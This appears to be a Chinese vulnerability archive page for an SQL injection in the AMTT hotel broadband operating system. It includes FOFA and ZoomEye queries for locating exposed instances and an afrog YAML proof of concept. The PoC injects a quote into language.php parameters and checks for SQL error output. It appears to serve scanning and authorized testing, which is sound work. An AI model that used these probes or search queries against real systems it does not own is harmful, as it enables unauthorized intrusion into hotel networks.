---
title: 'amtt-eflow-hsia-language-sqli: 安美数字酒店宽带运营系统SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 安美数字酒店宽带运营系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/amtt-eflow-hsia-language-sqli.yaml
biupoc_url: https://poc.biu.life/ti/m8WMATMX931fdV6wjNOo0lTwaGGqRr-SK6cdtRdYDbbxL6EzIWqr5Y7oqv2zSW6EKt68BuxkiAdhDycrmXPmj9qeLuMOj7y4tntl0YLI9lZv1MAVV2DasRxDJsJjmaOYOF6elOXivGZCHaoxog
references:
- https://github.com/zan8in/pocwiki/blob/main/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9FSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/amttgroup-user-get_ip-vlanid-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9F/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9Fget_ip.phpSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/amttgroup-user-list_qry-UserID-sqli.html
- https://cn-sec.com/archives/2137141.html
- https://www.ddpoc.com/DVB-2023-4886.html
- https://mrxn.net/jswz/amttgroup-get_user_enrollment-userid-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9F/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9Flist_qry.php%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/4057
- https://www.ddpoc.com/DVB-2024-6543.html
---

# amtt-eflow-hsia-language-sqli: 安美数字酒店宽带运营系统SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/m8WMATMX931fdV6wjNOo0lTwaGGqRr-SK6cdtRdYDbbxL6EzIWqr5Y7oqv2zSW6EKt68BuxkiAdhDycrmXPmj9qeLuMOj7y4tntl0YLI9lZv1MAVV2DasRxDJsJjmaOYOF6elOXivGZCHaoxog) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：安美数字酒店宽带运营系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="酒店宽带运营系统"zoomeye: app="安美数字酒店宽带运营系统"

## PoC

```yaml
id: amtt-eflow-hsia-language-sqli

info:
  name: 安美数字酒店宽带运营系统SQL注入漏洞
  author: qiwentaidi
  severity: high
  verified: true
  description: |-
    fofa: title="酒店宽带运营系统"
    zoomeye: app="安美数字酒店宽带运营系统"
  reference:
    - https://amttgroup.com/product-01-HSIA.html
  tags: amtt,eflow,hsia,sqli
  created: 2023/10/25

rules:
  r0:
    request:
      method: GET
      path: /language.php?Lately=&EditStatus=&Type=&Flag=edit&id='&Search=
    expression: response.status == 200 && response.body.bcontains(b'SQL syntax')
  r1:
    request:
      method: GET
      path: /language.php?Lately=&EditStatus=&Type='&Flag=edit&id=&Search=
    expression: response.status == 200 && response.body.bcontains(b'SQL syntax')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_amtt-eflow-hsia-language-sqli-安美数字酒店宽带运营系统sql注入漏洞.yaml`](../../pocs/2025/2025_amtt-eflow-hsia-language-sqli-安美数字酒店宽带运营系统sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/amtt-eflow-hsia-language-sqli.yaml
- https://github.com/zan8in/pocwiki/blob/main/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9FSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/amttgroup-user-get_ip-vlanid-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9F/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9Fget_ip.phpSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/amttgroup-user-list_qry-UserID-sqli.html
- https://cn-sec.com/archives/2137141.html
- https://www.ddpoc.com/DVB-2023-4886.html
- https://mrxn.net/jswz/amttgroup-get_user_enrollment-userid-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9F/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9Flist_qry.php%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/4057
- https://www.ddpoc.com/DVB-2024-6543.html
